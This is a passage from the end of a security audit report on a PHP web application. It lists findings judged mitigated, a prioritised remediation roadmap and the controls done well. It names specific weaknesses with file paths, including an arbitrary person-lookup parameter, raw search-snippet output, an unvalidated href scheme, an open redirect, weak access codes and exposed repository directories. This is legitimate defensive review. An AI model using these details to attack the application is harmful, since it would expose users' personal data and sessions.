(F-025/F-034: the pre-work `javascript:` href sink — one verifier rated F-025 uncertain/info and F-034 mitigated/info — is reported in the main body as F-025 "likely" and summarized as mitigated in Appendix B as F-034, since both describe the same sink and the only writer of `pre_work` found is CSV import / migrations. Fix the scheme validation regardless; it is cheap defense-in-depth on a public page.)

---

## 5. Appendix B — Investigated and assessed mitigated / not currently exploitable

These were traced to a sink but found non-exploitable under the current code and threat model. Listed so they are not re-reported; each is worth a low-priority hardening pass.

| Ref | Title | Why not currently exploitable |
|---|---|---|
| **F-027** | `session.use_strict_mode` not enabled — `DbSessionHandler` accepts attacker-chosen session IDs | Code claim accurate, but always-on SSO means `session_regenerate_id(true)` fires on the victim's first request (no pre-auth window), identity is re-derived from `REMOTE_USER` every request, and a cached-identity-vs-`REMOTE_USER` mismatch destroys the session — a fixed session can never carry a forged/elevated identity. Defense-in-depth: set `session.use_strict_mode=1`. |
| **F-028** | `requireCSRFToken()` silently no-ops on all non-POST requests | Latent design gap — every mutating action is dispatched only on POST (verified across root + sub-apps), and SameSite=Lax does not change that no GET-write exists today. Recommend explicit `405` on non-POST and enforcing CSRF on all unsafe methods. |
| **F-029** | `createLeaveEntry` trusts caller-supplied `person_idir` with no self/admin check | Latent foot-gun — the only web caller (`timeoff/my.php`) hardcodes the data keys and never forwards `person_idir`, so the parameter defaults to the authenticated user. Mirror the guard in `updateLeaveEntry`/`deleteLeaveEntry`. |
| **F-030** | No explicit `Cache-Control: no-store` on authenticated pages | PHP's session machinery (`session_start()` + default `session.cache_limiter='nocache'`) auto-emits `Cache-Control: no-store, no-cache, must-revalidate` + `Pragma: no-cache` on every authenticated page — verified at runtime. The source grep missed the implicit header. No action required. |
| **F-031** | `dev_router.php` blocks only `/vendor/composer/`, exposing phpunit-bundled jQuery 3.6.1 etc. | Dev-SAPI-only hygiene; the files are not referenced by any app page (no code execution). Change the block prefix to `/vendor/` and ensure prod web config denies the full tree. |
| **F-032** | Campaign HTML preview rendered in `<iframe srcdoc>` without `sandbox` | `html_body` is admin-authored (`requireAuth(1)`); not a cross-privilege sink today. Add `sandbox` to the preview iframes at `campaign_view.php:485` **and** `send_newsletter.php:526`. |
| **F-033** | Change-request wizard stages uploads in OS temp dir with attacker-controlled extension before MIME validation | Staged file lands in `sys_get_temp_dir()` (never web-served, never `include()`'d); the dangerous-extension file is discarded at finalize by the extension+MIME allowlist; `basename()` blocks traversal. Hygiene: validate at staging time and use a random temp name. |
| **F-034** | Open-access public page emits `pre_work` into `<a href>` without scheme validation | Same sink as F-025. Mitigated because no web write path for `courses.pre_work` was found (set only via CSV import/migrations). Fix the scheme allowlist defensively. |
| **F-035** | Partner contact-request handler redirects to unvalidated `Referer` header | Self-redirect only (attacker controls only their own browser's `Referer`); CSRF-protected and POST-only. Negligible. Redirect to a fixed in-app URL instead. |
| **F-036** | CSRF token single-per-session, never rotated on re-auth/privilege change | CSRF protection itself is sound (per-session secret, `hash_equals`, POST-enforced, SameSite=Lax). Only matters given a separate capture channel that would already defeat CSRF. Rotate the token alongside `session_regenerate_id(true)` as hardening. |
| **F-037** | **No SQL injection found** | Exhaustive trace of every dynamic-SQL shape (ORDER BY, IN(), WHERE builders, LIKE, FTS5 MATCH) confirms uniform parameterization and identifier whitelisting. No injection primitive for profiles A/B/C. Consider a CI grep/PHPStan rule against `.`-concatenation/`{$var}` in SQL strings to prevent regressions. |
| **F-038** | Several handlers call `requireCSRFToken()` at file top without a `REQUEST_METHOD` check | Safe by incidental `$_POST`-only input coupling (`surveys/update.php`, `surveys/export-csv.php`, `resource-review/controller.php`); `$_REQUEST` appears nowhere. Add an explicit `if (REQUEST_METHOD !== 'POST') { 405 }` gate. |
| **F-039** | Path-containment checks use prefix match without trailing-separator guard | Every cited site is independently guarded by a slash-free filename regex (`^[a-zA-Z0-9._-]+$`) + DB existence + explicit `..`/leading-slash rejection, so no traversal primitive exists. Normalize to `str_starts_with($base . DIRECTORY_SEPARATOR, ...)` (as `feedback/attachments.php:41-43` already does) for defense-in-depth. |
| **F-040** | `api_tokens`/`api_rate_limits` tables exist via migrations but no token issuance/verification implemented | Dormant — no runtime path consumes inbound tokens (the only `Bearer` usages are outbound clients). Forward-looking note: any future inbound-API-auth PR must hash tokens at rest, compare with `hash_equals`, generate with `random_bytes`, and enforce rate limits. |
| **F-041** | Vendored front-end libraries loaded without Subresource Integrity | Same-origin + committed-to-git + CSP `default-src 'self'` already provide the integrity guarantees SRI adds for CDN assets; the one genuine CDN reference (jsdelivr Bootstrap on open-access) correctly carries SRI. No action required. |
| **F-042** | Documentation hub renders synced/admin content via client-side Mermaid 11.13.0 (current, strict `securityLevel`) | Parsedown safe mode + Mermaid `securityLevel:"strict"` (bundle default, no app override) neutralize injection. Supply-chain note only: never set `securityLevel:'loose'` and track Mermaid CVEs. |

---

## 6. Remediation Roadmap

Prioritized by impact and effort, re-ordered after the §3.0 design-intent re-triage. The dominant first-pass theme — function-level authorization — is **largely by-design** (reversible + fully audited internal mutations); the genuinely external-facing and cross-boundary issues now lead.

### Priority 1 — External-facing exposure (highest impact)

1. **F-007** — Ship hardened IIS/Apache/Nginx configs (mirror `dev_router.php`'s block list) that deny `.git/`, `includes/`, `tools/`, `database/`, `tests/`, `vendor/`, and `*.sql`/`*.lock`/`*.md`/`*.db`. Reference them from `deployment.md`. First confirm whether IIS Windows Authentication already gates static files in production.
2. **F-005 / F-017** — Restrict `lookup-person.php` to the caller's own IDIR or to partner-authorized/admin users; remove the arbitrary `?idir`; add per-user/per-IP rate limiting on demographic-API-backed lookups; audit-log each lookup.
3. **F-002** — Stop echoing the FTS snippet raw (sentinel-marker + `htmlspecialchars`) at `search.php:507` and `documentation/index.php:241`.

### Priority 2 — Notification / side-effect abuse (medium impact, low-medium effort)

4. **F-008, F-021** — In `contact-request.php`, bind requester identity to the authenticated IDIR (server-side lookup), validate `partner_id` against `partners`, reject non-`@gov.bc.ca` submitter addresses, escape template substitutions, and add per-user rate limiting.
5. **F-015** — Move the `new-partner-form.php` rate limit to a durable IDIR/IP key; cap and dedupe inserts; do not confirm-email unverified submitter addresses.
6. **F-006 / F-010** — Gate only the **side-effecting** course-change transitions — `closeGitHubIssue()` and the stakeholder/team-wide email in `update-progress.php` and `controller.php` — behind stakeholder-or-`isAdmin()`. Leave the reversible, audited field edits open (by design).
7. **F-022** — Add a per-actor rate limit on `add-comment.php` to cap notification fan-out; validate `changeid` existence before notifying.
8. **F-004** — Add `&& isAdmin()` to the recipient-bearing function-membership branches in `function-map.php` (editing these reroutes/suppresses internal notification email).
9. **F-023** — Require `role_level >= 1` for `flag_files`/`flag_folder`/`flag_all_matching` in `content-inventory/controller.php`, or cap and audit-log per-user flagging.
10. **F-018** — Add a same-origin allowlist guard to the `?redirect` parameter (reuse the existing `links/controller.php` pattern).

### Priority 3 — Public open-access gate & TLS topology (deployment-side)

11. **F-012 / F-013 / F-014** — Front the public `openaccess/` directory with a web-server rate limit; raise the `set_code` minimum length/entropy; replace the `str_shuffle()` seed with `random_int`; consider per-partner codes.
12. **F-009 / F-020** — Confirm production TLS topology; honor `X-Forwarded-Proto` (trusted-proxy-gated) or hardcode `secure=true` + unconditional HSTS via a config constant; enable `session.use_strict_mode=1`.

### Priority 4 — Validation & input hardening (low impact)

13. **F-016 / F-003** — Add status / `approval_status` / `progress` whitelists for `classes_changes` and `courses_changes` before the UPDATE; repair or remove the dead `Completed`/`Closed` branch in `update-status.php` that references dropped columns.
14. **F-025 / F-034** — Add an http(s)-scheme allowlist for `pre_work` before emitting it as an href.
15. **F-019** — Replace raw `PDOException` messages with logged-server-side + generic-user-facing flash in `course_request.php`.
16. **CSP** — Plan removal of `'unsafe-inline'` from `script-src` (nonces/hashes) so a single missed escape is not directly exploitable.

### Priority 5 — By-design items & hygiene (no security change for the first item)

17. **F-001** — No server change (working as designed). When the add/retire UI is exposed to all users, keep `delete_team_history` admin-only (already the case); optionally constrain `member_role` to an allow-list for data quality.
18. **F-024** — Move partner contact requests to SQLite (atomic insert), or add `flock` + atomic rename; fix the admin-side `req_index`-keyed splice in `partners/index.php`.
19. **F-028 / F-038** — Explicit `405` on non-POST in mutating handlers; enforce CSRF on all unsafe methods.
20. **F-029** — Mirror the self/admin guard in `createLeaveEntry`.
21. **F-031, F-032, F-033, F-039** — Block all `/vendor/` in `dev_router.php` and prod; add `sandbox` to preview iframes; validate uploads at staging time; normalize path-containment checks to a separator-boundary helper.
22. **F-037** — Add a CI lint/PHPStan rule flagging SQL strings built by `.`-concatenation or `{$var}` interpolation outside the known-safe set.

---

## 7. Positive Observations — Controls Done Well

The audit found a number of security controls implemented to a high standard:

- **SQL injection: comprehensively defended (F-037).** Every web-reachable query uses prepared statements with bound parameters. Dynamic ORDER BY clauses (~16 sites) are uniformly whitelisted via `match()`-with-default or `in_array`-lookup-with-fallback; IN() lists use count-based placeholders; LIKE patterns add wildcards in PHP then bind the whole pattern; FTS5 MATCH input is sanitized **and** bound. No attacker-controlled value or identifier reaches a SQL string unparameterized. The one identifier-interpolation site (`query_helpers.php:38`) is regex-whitelisted, superadmin-only, and read-only.
- **Cryptography: correct use of libsodium (crypto-secrets map).** Encrypted app settings use `sodium_crypto_secretbox` (XSalsa20-Poly1305) with a per-value random nonce, a 32-byte key from `LSAPP_ENCRYPTION_KEY`, `sodium_memzero` cleanup, and AEAD-authenticated decryption that **fails closed**. CSRF tokens, profile-image filenames, series IDs, and the runtime open-access code use CSPRNGs (`random_bytes`/`random_int`).
- **CSRF: sound primitive.** 256-bit token (`bin2hex(random_bytes(32))`), constant-time verification (`hash_equals`), empty-token rejected. Combined with SameSite=Lax cookies and a POST-only mutation convention.
- **No hardcoded secrets.** A repo-wide search found no committed credentials/keys/tokens; settings pages mask saved secrets as `********` and never re-render plaintext; secrets are never logged (only key names + error messages).
- **Output encoding discipline (output-encoding map).** Despite no auto-escaping template engine, `htmlspecialchars()` is applied consistently at output sites; all 13 `new Parsedown()` instantiations call `setSafeMode(true)`; no PHP file echoes `$_GET`/`$_POST`/`$_REQUEST`/`$_SERVER`/`$_COOKIE` directly into HTML. The two public partner htmx handlers escape PSA-API responses field-by-field.
- **Mass-assignment defense on `role_level`.** `resolveEditablePersonFields` nulls `role_level` unless `$isSuper`, **and** `person_edit.php:163` re-checks `isSuperUser()` before writing — doubly guarded. Onboarding hardcodes `super='0'`/no `role_level` and decides auto-approval from a freshly re-queried demographic API record, explicitly ignoring hidden form fields.
- **Dev/test backdoors are SAPI-gated.** The `PHP_AUTH_USER` fallback fires only under `TEST_MODE`/`cli-server`; `dev_auth.php`'s REMOTE_USER spoofing is wrapped in `if (php_sapi_name()==='cli-server')`; `dev_router.php`'s block list denies `.git/`, `tools/`, `storage/`, `tests/`, `.env`. None are reachable under a production web SAPI.
- **File-upload handling.** Profile-image and feedback-attachment services use `finfo` MIME allowlists, size caps, random/safe filenames, and `realpath` containment. The course-repo zip extractor has a zip-slip guard (rejects `..`/leading-slash, `realpath` parent containment) and a slug regex.
- **Command execution is safe.** The two `exec`/`shell_exec` sites are super-gated + CSRF-protected and use `escapeshellarg` with hardcoded scripts/flags; `sync/index.php` uses `proc_open` with array args (no shell).
- **Session fixation hardening.** `session_regenerate_id(true)` on first successful auth (guarded by `$_SESSION['session_hardened']`); session destroyed+restarted on `REMOTE_USER` change. Database-backed sessions via `DbSessionHandler`.
- **CLI-only enforcement.** Backend scripts under `tools/`, sync workers, and migrations are guarded by `includes/runtime_guard.php` (`enforceCliOnly`).
- **Security headers present globally** (`auth.php:73-82`): `X-Content-Type-Options: nosniff`, `X-Frame-Options: SAMEORIGIN`, `Referrer-Policy`, `Permissions-Policy`, a `default-src 'self'` CSP, and HSTS when HTTPS is detected. (The `'unsafe-inline'` in `script-src`/`style-src` is the one weakness — it removes the CSP backstop for any missed escape; see Priority 4.)
- **Subresource Integrity where it matters.** The one genuine CDN reference (jsdelivr Bootstrap on the public open-access pages) carries `integrity`+`crossorigin`; same-origin vendored libraries are git-pinned and covered by CSP.

---

*End of report.*
